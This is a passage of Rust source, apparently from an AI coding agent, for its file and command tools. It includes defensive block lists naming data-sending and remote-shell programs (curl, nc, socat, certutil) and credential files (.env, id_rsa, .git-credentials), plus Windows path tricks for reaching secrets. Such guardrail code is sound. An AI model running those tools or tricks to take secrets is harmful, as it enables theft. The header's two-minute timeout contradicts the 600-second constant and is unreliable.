//! The tools that let the agent look at your files and change them: read, list, write, replace
//! text, delete, and run a command (which is also how it installs things).
//!
//! These are only used when a run is started with changes allowed. Every change goes through an
//! approver first (you, or a standing "yes" in autonomous mode), and a snapshot is taken before
//! the first one. Limits that are enforced here, in code:
//! - every path must be relative and inside the project, with no `..` and no symbolic links;
//! - `.git`, `.triple-m`, `.env` files and key files can be neither read nor changed;
//! - a command runs without a shell, in the project folder, for at most two minutes, and without
//!   any environment variable that looks like a secret;
//! - a short list of programs is refused: ones that can wipe a disk, take over the machine, or
//!   send files out.
//!
//! This is a guard against mistakes. The sandbox is in `sandbox`. Without it, a command you allow runs with your own
//! permissions and can do anything your account can, including things the list does not name.

use std::collections::BTreeMap;
use std::fs;
use std::path::{Component, Path, PathBuf};
use std::time::Duration;

use serde_json::Value;

use crate::checks::{run_check_full, worth_reading, CheckSpec, CheckStatus};

/// The most bytes one `write_file` may write.
pub const MAX_WRITE_BYTES: usize = 200_000;
/// The largest file the agent may read.
pub const MAX_READ_FILE_BYTES: u64 = 1_000_000;
/// The most bytes of a file returned in one `read_file`.
pub const READ_CHUNK_BYTES: usize = 3_000;
/// The longest a command may run.
pub const COMMAND_TIMEOUT: Duration = Duration::from_secs(600);
/// The most entries `list_files` returns.
pub const MAX_LIST_ENTRIES: usize = 150;
const MAX_COMMAND_PARTS: usize = 40;
const MAX_PART_BYTES: usize = 2_000;

/// Tools that only look. Available when changes are allowed, because fixing something needs the
/// file contents. File contents are sent to the model.
pub const LOOK_TOOLS: &[(&str, &str)] = &[
    ("search", "finds a text in the project's files and in their names, upper or lower case, and shows each place as path:line. The quickest way to find where something is. Input: the text, exactly as it stands in the code (no patterns). Optional extra field \"path\": a folder or file to search in."),
    ("list_files", "lists files in the project (3 levels deep). In a big project, large folders are shown with a count: list such a folder to see inside. Input: a folder path, or empty for the project root."),
    ("read_file", "shows a file's text, one part at a time, and says where the next part starts. Input: the path. Optional extra field \"start\": the line number to start from."),
];

/// The most places `search` shows for a model with a small allowance.
pub const MAX_SEARCH_RESULTS: usize = 40;
/// The most places read before a search stops counting.
const MAX_SEARCH_COUNT: usize = 5_000;
/// How many places of one file are shown when there are too many to show all.
const SEARCH_PER_FILE: usize = 3;
/// Built or downloaded folders, which are not the project's own code.
const SKIPPED_FOLDERS: &[&str] = &[
    "target",
    "node_modules",
    ".venv",
    "venv",
    "__pycache__",
    ".next",
];
const MAX_SEARCH_LINE: usize = 160;
const MAX_SEARCH_FILES: usize = 20_000;

/// Tools that change things. Each one needs approval.
pub const CHANGE_TOOLS: &[(&str, &str)] = &[
    ("write_file", "creates or overwrites a file. Fields: \"path\" and \"content\" (the whole new file)."),
    ("replace_text", "changes part of a file. Fields: \"path\", \"old\" (text that appears exactly once in the file) and \"new\". Use whole lines, with the spaces at the start of each."),
    ("insert_text", "adds new lines to a file and changes nothing else. Fields: \"path\", \"new\" (the lines to add) and \"line\": the number of the line they go in front of, or \"end\" for after the last line."),
    ("delete_path", "deletes a file or a folder. Field: \"path\"."),
    ("run_command", "runs one program with no shell, in the project folder. Also how you install: for example [\"cargo\", \"add\", \"serde\"] or [\"npm\", \"install\", \"left-pad\"]. Field: \"command\", a list of strings: the program, then its arguments."),
];

/// A change the agent wants to make.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum Mutation {
    Write {
        path: String,
        content: String,
    },
    Replace {
        path: String,
        old: String,
        new: String,
    },
    Delete {
        path: String,
    },
    Run {
        command: Vec<String>,
    },
}

pub fn is_look_tool(name: &str) -> bool {
    LOOK_TOOLS.iter().any(|(n, _)| *n == name)
}

pub fn is_change_tool(name: &str) -> bool {
    CHANGE_TOOLS.iter().any(|(n, _)| *n == name)
}

/// Names that can be neither read nor changed.
pub(crate) fn is_protected_name(name: &str) -> bool {
    let lower = name.to_ascii_lowercase();
    if lower == ".git" || lower == ".triple-m" {
        return true;
    }
    if lower == ".env"
        || (lower.starts_with(".env.")
            && !(lower.ends_with(".example")
                || lower.ends_with(".sample")
                || lower.ends_with(".template")))
    {
        return true;
    }
    const FILES: &[&str] = &[
        "id_rsa",
        "id_dsa",
        "id_ecdsa",
        "id_ed25519",
        ".npmrc",
        ".netrc",
        ".pypirc",
        ".git-credentials",
    ];
    if FILES.contains(&lower.as_str()) {
        return true;
    }
    [".pem", ".key", ".p12", ".pfx"]
        .iter()
        .any(|ext| lower.ends_with(ext))
}

/// Turns a path from the model into a path inside the project, or says why it cannot be used.
/// The path must be relative, must not contain `..`, must not pass through a symbolic link, and
/// must not name a protected file or folder.
pub fn confine(root: &Path, text: &str) -> Result<PathBuf, String> {
    let cleaned = text.trim().replace('\\', "/");
    if cleaned.is_empty() {
        return Err("a path is needed.".to_string());
    }
    let mut parts: Vec<&std::ffi::OsStr> = Vec::new();
    let rel = Path::new(&cleaned);
    for component in rel.components() {
        match component {
            Component::Normal(part) => parts.push(part),
            Component::CurDir => {}
            _ => return Err("the path must be relative and inside the project.".to_string()),
        }
    }
    if parts.is_empty() {
        return Err(
            "the path must name something inside the project, not the project itself.".to_string(),
        );
    }
    for part in &parts {
        let name = part.to_string_lossy();
        // On Windows a colon names a stream of a file (`.env::$DATA` is the secrets file), a
        // trailing dot or space is dropped (`.env.` is `.env`), and `ENV~1` is a short name for
        // a long one. Refusing all of them closes those ways around the protected-name check.
        if name.contains(':')
            || name.ends_with('.')
            || name.ends_with(' ')
            || name
                .as_bytes()
                .windows(2)
                .any(|w| w[0] == b'~' && w[1].is_ascii_digit())
        {
            return Err(format!(
                "'{name}' is not allowed: names with a colon, a trailing dot or space, or a ~number are refused."
            ));
        }
        if part.to_str().is_some_and(is_protected_name) {
            return Err(format!(
                "'{}' is protected (git data, secrets, keys and triple-m's own files) and cannot be read or changed.",
                part.to_string_lossy()
            ));
        }
    }
    let mut full = root.to_path_buf();
    for part in parts {
        full.push(part);
        match fs::symlink_metadata(&full) {
            Ok(meta) if meta.file_type().is_symlink() => {
                return Err(
                    "the path goes through a symbolic link, which is not allowed.".to_string(),
                );
            }
            _ => {}
        }
    }
    Ok(full)
}

fn display(root: &Path, full: &Path) -> String {
    full.strip_prefix(root)
        .unwrap_or(full)
        .to_string_lossy()
        .replace('\\', "/")
}

/// `list_files`: the files and folders below `input`, three levels deep.
pub fn list_files(root: &Path, input: &str) -> Result<String, String> {
    list_files_up_to(root, input, MAX_LIST_ENTRIES)
}

/// `list_files` with room for `most` entries. The upper levels come first. A folder that does not
/// fit is shown with a count, so one large folder cannot hide the rest of the project.
pub fn list_files_up_to(root: &Path, input: &str, most: usize) -> Result<String, String> {
    let start = if input.trim().is_empty() || input.trim() == "." {
        root.to_path_buf()
    } else {
        confine(root, input)?
    };
    let meta = fs::symlink_metadata(&start).map_err(|e| format!("cannot read that folder: {e}"))?;
    if !meta.is_dir() {
        return Err("that path is not a folder.".to_string());
    }
    let mut out = shown_entries(root, &start);
    let mut stopped = out.len() > most;
    out.truncate(most);
    let mut folders: Vec<String> = out.iter().filter(|e| e.ends_with('/')).cloned().collect();
    let mut notes: BTreeMap<String, usize> = BTreeMap::new();
    for _ in 0..2 {
        let mut next = Vec::new();
        for folder in folders {
            let inside = shown_entries(root, &root.join(&folder));
            if out.len() + inside.len() > most {
                stopped = true;
                notes.insert(folder, inside.len());
                continue;
            }
            next.extend(inside.iter().filter(|e| e.ends_with('/')).cloned());
            out.extend(inside);
        }
        folders = next;
    }
    out.sort();
    if out.is_empty() {
        return Ok("(empty)\n".to_string());
    }
    let mut text = String::new();
    for entry in &out {
        text.push_str(entry);
        if let Some(count) = notes.get(entry) {
            text.push_str(&format!(" ({count} entries, not shown)"));
        }
        text.push('\n');
    }
    if stopped {
        text.push_str(&format!(
            "[stopped at {most} entries. List one folder to see more of it.]\n"
        ));
    }
    Ok(text)
}

/// What is directly in one folder, without protected names, links and downloaded or built files.
fn shown_entries(root: &Path, dir: &Path) -> Vec<String> {
    let Ok(entries) = fs::read_dir(dir) else {
        return Vec::new();
    };
    let mut out: Vec<String> = entries
        .flatten()
        .filter_map(|entry| {
            let name = entry.file_name().to_string_lossy().to_string();
            if is_protected_name(&name) || SKIPPED_FOLDERS.contains(&name.as_str()) {
                return None;
            }
            let meta = fs::symlink_metadata(entry.path()).ok()?;
            if meta.file_type().is_symlink() {
                return None;
            }
            let shown = display(root, &entry.path());
            Some(if meta.is_dir() {
                format!("{shown}/")
            } else {
                shown
            })
        })
        .collect();
    out.sort();
    out
}

/// `search`: every line that holds `text`, whatever the case, below `within`.
pub fn search(root: &Path, text: &str, within: &str) -> Result<String, String> {
    search_up_to(root, text, within, MAX_SEARCH_RESULTS)
}

/// `search` that shows at most `most` places. When there are more, each file shows its first few,
/// so one file that is full of the text cannot hide the others.
pub fn search_up_to(root: &Path, text: &str, within: &str, most: usize) -> Result<String, String> {
    let wanted = text.trim().to_lowercase();
    if wanted.is_empty() {
        return Err("search needs the text to look for.".to_string());
    }
    let start = match within.trim() {
        "" | "." => root.to_path_buf(),
        path => confine(root, path)?,
    };
    if fs::symlink_metadata(&start).is_err() {
        return Err("there is nothing at that path.".to_string());
    }
    let mut files = Vec::new();
    let mut by_file: Vec<(String, Vec<String>)> = Vec::new();
    let mut total = 0;
    let mut complete = collect_searchable(&start, &mut files);
    files.sort();
    for file in &files {
        if total >= MAX_SEARCH_COUNT {
            break;
        }
        let shown = display(root, file);
        let mut found = Vec::new();
        if shown.to_lowercase().contains(&wanted) {
            found.push(format!("{shown} (the file's name)"));
        }
        let content = match fs::read(file) {
            Ok(bytes) => String::from_utf8(bytes).unwrap_or_default(),
            Err(_) => {
                complete = false;
                String::new()
            }
        };
        let content = crate::secrets::mask_private_key_bodies(&content);
        for (i, line) in content.lines().enumerate() {
            let Some(at) = line.to_lowercase().find(&wanted) else {
                continue;
            };
            // Of a very long line, show the part around the place.
            let before = line.char_indices().filter(|(byte, _)| *byte < at).count();
            let part: String = line
                .chars()
                .skip(before.saturating_sub(MAX_SEARCH_LINE / 2))
                .take(MAX_SEARCH_LINE)
                .collect();
            found.push(format!("{shown}:{}: {}", i + 1, part.trim()));
        }
        total += found.len();
        if !found.is_empty() {
            by_file.push((shown, found));
        }
    }
    let per_file = if total > most { SEARCH_PER_FILE } else { most };
    let (mut lines, mut files_shown) = (Vec::new(), 0);
    for (name, found) in &by_file {
        if lines.len() >= most {
            break;
        }
        files_shown += 1;
        let room = per_file.min(most - lines.len());
        lines.extend(found.iter().take(room).cloned());
        if found.len() > room {
            lines.push(format!("{name}: {} more in this file", found.len() - room));
        }
    }
    let mut out = if lines.is_empty() {
        "(not found)\n".to_string()
    } else {
        lines.join("\n") + "\n"
    };
    if total > most {
        let least = if total >= MAX_SEARCH_COUNT {
            "at least "
        } else {
            ""
        };
        out.push_str(&format!(
            "[{least}{total} places in {} files; {files_shown} files are shown. Search for a longer text, or in one folder or file.]\n",
            by_file.len()
        ));
    }
    if !complete {
        out.push_str(
            "[some files were too big or could not be read, so they were not searched.]\n",
        );
    }
    Ok(out)
}

/// The files that `search` looks in. Returns false when some were left out for their size or
/// number.
fn collect_searchable(path: &Path, files: &mut Vec<PathBuf>) -> bool {
    let Ok(meta) = fs::symlink_metadata(path) else {
        return false;
    };
    if meta.is_file() {
        if meta.len() > MAX_READ_FILE_BYTES || files.len() >= MAX_SEARCH_FILES {
            return false;
        }
        files.push(path.to_path_buf());
        return true;
    }
    if !meta.is_dir() {
        // A link. Where it leads may be outside the project.
        return true;
    }
    let Ok(entries) = fs::read_dir(path) else {
        return false;
    };
    let mut complete = true;
    for entry in entries.flatten() {
        let name = entry.file_name().to_string_lossy().to_string();
        if !is_protected_name(&name) && !SKIPPED_FOLDERS.contains(&name.as_str()) {
            complete &= collect_searchable(&entry.path(), files);
        }
    }
    complete
}

/// `read_file`: up to `READ_CHUNK_BYTES` of a text file, from line `start` (default 1).
pub fn read_file(root: &Path, input: &str, start: usize) -> Result<String, String> {
    read_file_up_to(root, input, start, READ_CHUNK_BYTES)
}

/// `read_file` that shows at most `most` bytes at a time.
pub fn read_file_up_to(
    root: &Path,
    input: &str,
    start: usize,
    most: usize,
) -> Result<String, String> {
    let full = confine(root, input)?;
    let meta = fs::symlink_metadata(&full).map_err(|e| format!("cannot read that file: {e}"))?;
    if !meta.is_file() {
        return Err("that path is not a regular file.".to_string());
    }
    if meta.len() > MAX_READ_FILE_BYTES {
        return Err(format!("that file is over {MAX_READ_FILE_BYTES} bytes."));
    }
    let bytes = fs::read(&full).map_err(|e| format!("cannot read that file: {e}"))?;
    let text = String::from_utf8(bytes).map_err(|_| "that file is not text.".to_string())?;
    // Done on the whole file, because a piece from the middle of a key has nothing in it that
    // shows what it is.
    let text = crate::secrets::mask_private_key_bodies(&text);
    let first = start.max(1);
    let total = text.lines().count();
    let mut out = String::new();
    let mut next_line = first;
    for (i, line) in text.lines().enumerate().skip(first - 1) {
        if out.len() + line.len() + 1 > most {
            if out.is_empty() {
                // A single very long line: show the start of it.
                let mut end = most.min(line.len());
                while !line.is_char_boundary(end) {
                    end -= 1;
                }
                out.push_str(&line[..end]);
                out.push('\n');
                next_line = i + 2;
            }
            break;
        }
        out.push_str(line);
        out.push('\n');
        next_line = i + 2;
    }
    if next_line <= total {
        if first == 1 && most > READ_CHUNK_BYTES {
            out.push_str(&outline(&text, next_line));
        }
        out.push_str(&format!(
            "[showing lines {first}-{}. The file has {total} lines. Use \"start\": {next_line} for more.]\n",
            next_line - 1
        ));
    } else if out.is_empty() {
        out.push_str(&format!(
            "[the file has {total} lines; nothing at line {first}.]\n"
        ));
    } else if first > 1 {
        out.push_str(&format!(
            "[showing lines {first}-{total}. This is the end of the file.]\n"
        ));
    }
    Ok(out)
}

/// The most bytes of an outline.
const OUTLINE_BYTES: usize = 5_000;
const OUTLINE_LINE: usize = 90;

/// Whether a line begins a function, type or the like, in the common languages.
fn begins_a_part(line: &str) -> bool {
    const BEFORE: &[&str] = &[
        "pub",
        "pub(crate)",
        "pub(super)",
        "async",
        "unsafe",
        "export",
        "default",
        "public",
        "private",
        "protected",
        "static",
        "abstract",
        "final",
    ];
    const KINDS: &[&str] = &[
        "fn",
        "struct",
        "enum",
        "trait",
        "impl",
        "mod",
        "macro_rules!",
        "def",
        "class",
        "function",
        "interface",
        "type",
        "func",
        "namespace",
        "module",
    ];
    // `impl<T>` and `function*` are the same words with something attached.
    let word = |w: &str| KINDS.contains(&w.split(['<', '*', '(']).next().unwrap_or(w));
    let mut words = line.split_whitespace().skip_while(|w| BEFORE.contains(w));
    let first = words.next().unwrap_or("");
    // A constant is only of interest at the outer level.
    word(first) || (first == "const" && !line.starts_with(char::is_whitespace))
}

/// The functions and types from line `from` on, each with its line number, so that a model can go
/// straight to the right part of a long file. When that is too much, only the outer ones.
fn outline(text: &str, from: usize) -> String {
    let parts = |outer: bool| -> Vec<String> {
        text.lines()
            .enumerate()
            .skip(from - 1)
            .filter(|(_, l)| begins_a_part(l) && !(outer && l.starts_with(char::is_whitespace)))
            .map(|(i, l)| {
                let l: String = l.trim_end().chars().take(OUTLINE_LINE).collect();
                format!("{}: {l}\n", i + 1)
            })
            .collect()
    };
    let size = |list: &[String]| list.iter().map(String::len).sum::<usize>();
    let mut list = parts(false);
    if size(&list) > OUTLINE_BYTES {
        list = parts(true);
    }
    while size(&list) > OUTLINE_BYTES {
        list.pop();
    }
    if list.is_empty() {
        return String::new();
    }
    format!(
        "[further down in this file, by line number:]\n{}",
        list.concat()
    )
}

fn text_field(args: &Value, key: &str) -> Option<String> {
    args.get(key).and_then(Value::as_str).map(str::to_string)
}

/// The most lines of a file shown back after an edit.
const SHOWN_LINES: usize = 40;

/// A file up to this size is shown whole when an edit does not match it.
const SHOWN_BYTES: usize = 3_000;

const COMMAND_FORM: &str = "run_command needs a \"command\" field: a list of strings, the program \
and then its arguments, for example {\"action\": \"run_command\", \"command\": [\"python3\", \"-m\", \
\"unittest\"], \"reason\": \"...\"}. There is no shell, so no quotes, pipes or variables.";

/// Some models write the command as one line. That is fine while it is only plain words: anything
/// a shell would treat in its own way is refused, so what runs is always what was written.
fn plain_words(line: &str) -> Option<Vec<Value>> {
    let plain = |c: char| c.is_alphanumeric() || " -_./:=@+,%".contains(c);
    let words: Vec<Value> = line
        .split(' ')
        .filter(|w| !w.is_empty())
        .map(Value::from)
        .collect();
    (!words.is_empty() && line.chars().all(plain)).then_some(words)
}

/// Reads a change from the model's JSON. `input` is the plain "input" field, used as the path when
/// there is no "path" field.
pub fn parse_mutation(name: &str, args: &Value, input: &str) -> Result<Mutation, String> {
    let path = || {
        text_field(args, "path")
            .filter(|p| !p.trim().is_empty())
            .or_else(|| Some(input.to_string()).filter(|p| !p.trim().is_empty()))
            .ok_or_else(|| format!("{name} needs a \"path\" field."))
    };
    match name {
        "write_file" => {
            let content = text_field(args, "content")
                .ok_or("write_file needs a \"content\" field with the whole file.")?;
            if content.len() > MAX_WRITE_BYTES {
                return Err(format!("the content is over {MAX_WRITE_BYTES} bytes."));
            }
            Ok(Mutation::Write {
                path: path()?,
                content,
            })
        }
        "replace_text" => {
            let old = text_field(args, "old").filter(|o| !o.is_empty());
            let new = text_field(args, "new");
            match (old, new) {
                (Some(old), Some(new)) => {
                    if new.len() > MAX_WRITE_BYTES {
                        return Err(format!("the new text is over {MAX_WRITE_BYTES} bytes."));
                    }
                    Ok(Mutation::Replace {
                        path: path()?,
                        old,
                        new,
                    })
                }
                _ => Err(
                    "replace_text needs \"path\", a non-empty \"old\" and a \"new\".".to_string(),
                ),
            }
        }
        "delete_path" => Ok(Mutation::Delete { path: path()? }),
        "run_command" => {
            let text = text_field(args, "command").unwrap_or_else(|| input.to_string());
            let list = match args.get("command").or_else(|| args.get("input")) {
                Some(Value::Array(list)) => list.clone(),
                _ => plain_words(&text).ok_or(COMMAND_FORM)?,
            };
            let mut command = Vec::new();
            for item in &list {
                let part = item
                    .as_str()
                    .ok_or("every part of \"command\" must be a string.")?;
                if part.len() > MAX_PART_BYTES || part.contains('\0') {
                    return Err("a part of the command is too long or invalid.".to_string());
                }
                command.push(part.to_string());
            }
            if command.is_empty() || command.len() > MAX_COMMAND_PARTS {
                return Err(format!("the command needs 1 to {MAX_COMMAND_PARTS} parts."));
            }
            Ok(Mutation::Run { command })
        }
        other => Err(format!("'{other}' is not a change tool.")),
    }
}

fn preview(text: &str) -> String {
    const LIMIT: usize = 1_500;
    if text.len() <= LIMIT {
        return text.to_string();
    }
    let mut end = LIMIT;
    while !text.is_char_boundary(end) {
        end -= 1;
    }
    format!("{}\n... [{} more bytes]", &text[..end], text.len() - end)
}

impl Mutation {
    /// The exact action in words, for the approval question and the log. Control characters are
    /// removed, so the text cannot use terminal escapes to hide or change what is being asked.
    pub fn describe(&self) -> String {
        crate::secrets::strip_controls(&self.describe_raw())
    }

    fn describe_raw(&self) -> String {
        match self {
            Mutation::Write { path, content } => format!(
                "WRITE the file {path} ({} bytes). This replaces it if it exists. New content:\n{}",
                content.len(),
                preview(content)
            ),
            Mutation::Replace { path, old, new } => format!(
                "CHANGE the file {path}. Replace this text:\n{}\nwith this text:\n{}",
                preview(old),
                preview(new)
            ),
            Mutation::Delete { path } => {
                format!("DELETE {path} (a file, or a folder and all inside it)")
            }
            Mutation::Run { command } => format!("RUN this command: {}", command.join(" ")),
        }
    }

    /// A one-line label for logs.
    pub fn short(&self) -> String {
        match self {
            Mutation::Write { path, .. } => format!("write {path}"),
            Mutation::Replace { path, .. } => format!("change {path}"),
            Mutation::Delete { path } => format!("delete {path}"),
            Mutation::Run { command } => format!("run {}", command.join(" ")),
        }
    }
}

/// Programs that are refused, with the reason given back to the model.
fn refused_program(name: &str, args: &[String]) -> Option<&'static str> {
    const WIPE: &[&str] = &[
        "sudo", "su", "doas", "runas", "format", "mkfs", "dd", "diskpart", "shutdown", "reboot",
        "halt", "poweroff", "shred", "fdisk", "chown", "chmod", "icacls", "takeown", "chroot",
        "unshare", "nsenter", "regsvr32", "rundll32", "mshta", "msiexec", "schtasks", "crontab",
        "at", "reg", "sc", "net",
    ];
    const DELETE: &[&str] = &["rm", "rmdir", "del", "erase", "rd", "unlink"];
    const SEND: &[&str] = &[
        "curl",
        "wget",
        "nc",
        "ncat",
        "netcat",
        "scp",
        "sftp",
        "ssh",
        "ftp",
        "telnet",
        "rsync",
        "invoke-webrequest",
        "iwr",
        "certutil",
        "bitsadmin",
        "socat",
        "tftp",
    ];
    const SHELLS: &[&str] = &[
        "sh",
        "bash",
        "zsh",
        "fish",
        "dash",
        "ksh",
        "csh",
        "tcsh",
        "cmd",
        "powershell",
        "pwsh",
        "wsl",
        "wscript",
        "cscript",
    ];
    // Programs whose job is to start another program. They would let a refused program through.
    const WRAPPERS: &[&str] = &[
        "env", "xargs", "nohup", "nice", "timeout", "time", "command", "exec", "busybox", "setsid",
        "stdbuf", "start", "eval", "watch", "strace", "ltrace", "gdb", "script", "doas",
        "parallel",
    ];
    if WIPE.contains(&name) {
        return Some("this program can damage the machine or take it over, so it is refused");
    }
    if DELETE.contains(&name) {
        return Some("use the delete_path tool to delete, so a snapshot covers it");
    }
    if SEND.contains(&name) {
        return Some("this program can send files off the machine, so it is refused");
    }
    if WRAPPERS.contains(&name) {
        return Some("it starts other programs, which would get around the refusal list; run the program directly");
    }
    if name == "find"
        && args.iter().any(|a| {
            matches!(
                a.as_str(),
                "-exec" | "-execdir" | "-ok" | "-okdir" | "-delete"
            )
        })
    {
        return Some("find with -exec or -delete would run or delete things outside the checks");
    }
    if SHELLS.contains(&name) {
        return Some(
            "a shell would run text that nobody checked; run the program directly instead",
        );
    }
    if name == "git" {
        const NO: &[&str] = &[
            "push",
            "clean",
            "remote",
            "config",
            "credential",
            "submodule",
            "filter-branch",
            "send-email",
            "daemon",
            "http-backend",
            "fast-import",
        ];
        // Anywhere in the arguments, because `git -c x=y push` and `git --git-dir=. push`
        // put other words before the subcommand.
        if args.iter().any(|a| NO.contains(&a.as_str())) {
            return Some("this git command changes history, settings or sends work off the machine, so it is refused");
        }
        let runs_programs = |a: &str| {
            a == "-c"
                || a == "-O"
                || a.starts_with("-O")
                || a.starts_with("--config-env")
                || a.starts_with("--upload-pack")
                || a.starts_with("--receive-pack")
                || a.starts_with("--exec-path")
                || a.starts_with("--open-files-in-pager")
                || a.starts_with("--ext-diff")
        };
        if args.iter().any(|a| runs_programs(a)) {
            return Some("this git option can make git run another program, so it is refused");
        }
        if args.iter().any(|a| a == "--hard") {
            return Some("a hard reset throws work away, so it is refused");
        }
    }
    None
}

/// Whether a command that succeeded can count as proof that a change works. Commands that only
/// look around, install, format or print a version succeed whatever the change did. This stops
/// the easy way out; it cannot tell a real test from one that checks nothing.
pub fn can_prove(command: &[String]) -> bool {
    const LOOKS: &[&str] = &[
        "ls", "dir", "tree", "pwd", "cd", "echo", "printf", "cat", "type", "more", "less", "head",
        "tail", "wc", "grep", "egrep", "fgrep", "rg", "ag", "find", "findstr", "fd", "which",
        "where", "whoami", "file", "stat", "du", "df", "date", "true", "sleep", "git", "gh",
        "mkdir", "touch", "cp", "copy", "mv", "move", "ln", "sed", "awk", "sort", "uniq", "cut",
        "tr", "tee", "code", "open",
    ];
    // The first word after the program that says what a package manager or toolchain will do.
    const NOT_CHECKS: &[&str] = &[
        "add",
        "install",
        "i",
        "ci",
        "update",
        "upgrade",
        "fetch",
        "get",
        "remove",
        "uninstall",
        "list",
        "ls",
        "search",
        "view",
        "info",
        "show",
        "init",
        "new",
        "clean",
        "fmt",
        "format",
        "help",
        "version",
        "env",
        "metadata",
        "tree",
        "config",
    ];
    const TOOLCHAINS: &[&str] = &[
        "cargo", "npm", "yarn", "pnpm", "pip", "pip3", "uv", "poetry", "gem", "bundle", "go",
        "dotnet", "nuget", "rustup",
    ];
    let Some(program) = command.first() else {
        return false;
    };
    let name = program_name(program);
    let args = &command[1..];
    if LOOKS.contains(&name.as_str()) {
        return false;
    }
    if args.len() == 1
        && matches!(
            args[0].as_str(),
            "--version" | "-V" | "-version" | "--help" | "-h"
        )
    {
        return false;
    }
    if TOOLCHAINS.contains(&name.as_str()) {
        let word = args
            .iter()
            .find(|a| !a.starts_with('-') && !a.starts_with('+'));
        return word.is_some_and(|w| !NOT_CHECKS.contains(&w.as_str()));
    }
    // `python -m pip install x` is an install too.
    !args
        .windows(2)
        .any(|w| w[0] == "-m" && matches!(w[1].as_str(), "pip" | "venv" | "ensurepip"))
}

/// Why a command may not name a protected file, such as `cat .env`: its output goes to the
/// model. Reading `.env` with `read_file` is refused, so this closes the way around it.
fn names_protected_file(root: &Path, command: &[String]) -> Option<String> {
    let mut leaves_out = false;
    for arg in command.iter().skip(1) {
        // `--exclude-dir=.git`, `--exclude .env` and `!.env` keep a file out, which is fine.
        let excludes = arg.starts_with('!')
            || arg.starts_with("--exclude")
            || arg.starts_with("--ignore")
            || arg.starts_with("--skip");
        let skip = excludes || leaves_out;
        leaves_out = excludes && !arg.contains('=') && !arg.starts_with('!');
        if skip {
            continue;
        }
        // `--file=.env` and `HEAD:.env` name a file after a mark.
        for piece in arg.split(['=', ':', ',']).chain([arg.as_str()]) {
            let named = piece
                .split(['/', '\\'])
                .find(|part| is_protected_name(part));
            if let Some(part) = named {
                // Names such as `obj.key` are common in code, so an ending alone counts only
                // when such a file is there.
                let by_ending = !part.starts_with('.') && !part.starts_with("id_");
                if !by_ending || fs::symlink_metadata(root.join(piece)).is_ok() {
                    return Some(part.to_string());
                }
            }
        }
    }
    None
}

/// The text left where a credential was removed must never be written into a file: it would
/// replace the real value, which the model never saw.
fn writes_placeholder(root: &Path, path: &str, text: &str) -> bool {
    use crate::secrets::REDACTED;
    text.contains(REDACTED)
        && !confine(root, path)
            .and_then(|full| read_text(&full))
            .is_ok_and(|old| old.contains(REDACTED))
}

const PLACEHOLDER_MESSAGE: &str = "the text holds [REDACTED], which stands for a secret you were not shown. Writing it would destroy the real value. Use replace_text on other lines and leave the secret's line alone.";

/// The program name used for the refusal list: the last path part, lower case, without `.exe`.
fn program_name(program: &str) -> String {
    let last = program.rsplit(['/', '\\']).next().unwrap_or(program);
    let lower = last.to_ascii_lowercase();
    for ext in [".exe", ".cmd", ".bat", ".com", ".ps1"] {
        if let Some(stripped) = lower.strip_suffix(ext) {
            return stripped.to_string();
        }
    }
    lower
}

/// Package managers and git commands that download things. Refused when local-only is on.
fn fetches_from_network(name: &str, args: &[String]) -> bool {
    const MANAGERS: &[&str] = &[
        "npm", "npx", "yarn", "pnpm", "pip", "pip3", "pipx", "uv", "poetry", "gem", "bundle",
        "brew", "apt", "apt-get", "dnf", "yum", "choco", "winget", "scoop", "nuget", "dotnet",
        "go", "mvn", "gradle",
    ];
    const FETCH_WORDS: &[&str] = &[
        "install", "i", "add", "update", "upgrade", "fetch", "get", "download", "ci", "restore",
        "sync", "publish", "push", "pull", "clone", "dlx", "create", "exec", "x", "tool",
    ];
    let sub = args
        .iter()
        .find(|a| !a.starts_with('-'))
        .map(String::as_str);
    match name {
        "cargo" => matches!(
            sub,
            Some("add" | "install" | "update" | "fetch" | "publish" | "search")
        ),
        "git" => matches!(
            sub,
            Some("clone" | "fetch" | "pull" | "push" | "ls-remote" | "submodule")
        ),
        "npx" | "pipx" | "uvx" => true,
        n if MANAGERS.contains(&n) => sub.is_some_and(|s| FETCH_WORDS.contains(&s)),
        _ => false,
    }
}

/// Package installs that pull from somewhere other than the normal registry: a web address, a git
/// repository, or a changed index or registry. A hostile source can run code on this computer when
/// it is installed, so these are refused even though ordinary installs are allowed.
fn installs_from_elsewhere(name: &str, args: &[String]) -> bool {
    const MANAGERS: &[&str] = &[
        "npm", "yarn", "pnpm", "pip", "pip3", "uv", "poetry", "gem", "bundle", "cargo", "go",
        "nuget", "dotnet", "mvn", "gradle", "python", "python3", "py",
    ];
    const SOURCE_FLAGS: &[&str] = &[
        "--index-url",
        "-i",
        "--extra-index-url",
        "--find-links",
        "-f",
        "--trusted-host",
        "--registry",
        "--git",
        "--source",
        "-s",
        "--repository",
        "--proxy",
    ];
    if !MANAGERS.contains(&name) {
        return false;
    }
    // python -m pip ... is pip; plain python or python script.py is not an install.
    if matches!(name, "python" | "python3" | "py") {
        let is_pip = args.windows(2).any(|w| w[0] == "-m" && w[1] == "pip");
        if !is_pip {
            return false;
        }
    }
    // Only installs matter here: `cargo run -- http://localhost` is not one.
    const INSTALL_WORDS: &[&str] = &[
        "install", "i", "add", "get", "update", "upgrade", "ci", "sync", "tool", "global", "dlx",
        "create", "restore", "fetch",
    ];
    if !args.iter().any(|a| INSTALL_WORDS.contains(&a.as_str())) {
        return false;
    }
    args.iter().any(|a| {
        let lower = a.to_ascii_lowercase();
        let flag = lower.split('=').next().unwrap_or("");
        SOURCE_FLAGS.contains(&flag)
            || lower.contains("://")
            || lower.starts_with("git+")
            || lower.starts_with("github:")
            || lower.starts_with("git@")
    })
}

/// Checks a command before it is shown or run. Returns the reason when it is refused.
pub fn check_command(command: &[String]) -> Result<(), String> {
    check_command_with(command, crate::model::local_only())
}

/// `check_command`, with local-only given instead of read from the environment.
pub fn check_command_with(command: &[String], local_only: bool) -> Result<(), String> {
    let program = command.first().ok_or("the command is empty.")?;
    let path = Path::new(program);
    if path.is_absolute() || program.starts_with('/') || program.starts_with('\\') {
        return Err(
            "the program must be a name such as cargo, or a path inside the project.".to_string(),
        );
    }
    if path
        .components()
        .any(|c| matches!(c, Component::ParentDir | Component::Prefix(_)))
    {
        return Err("the program path must stay inside the project.".to_string());
    }
    let name = program_name(program);
    if let Some(reason) = refused_program(&name, &command[1..]) {
        return Err(format!("'{name}' is refused: {reason}."));
    }
    if installs_from_elsewhere(&name, &command[1..]) {
        return Err(format!(
            "'{name}' would install from a web address, a git repository or a changed registry, which is refused. Use the normal registry and an exact package name."
        ));
    }
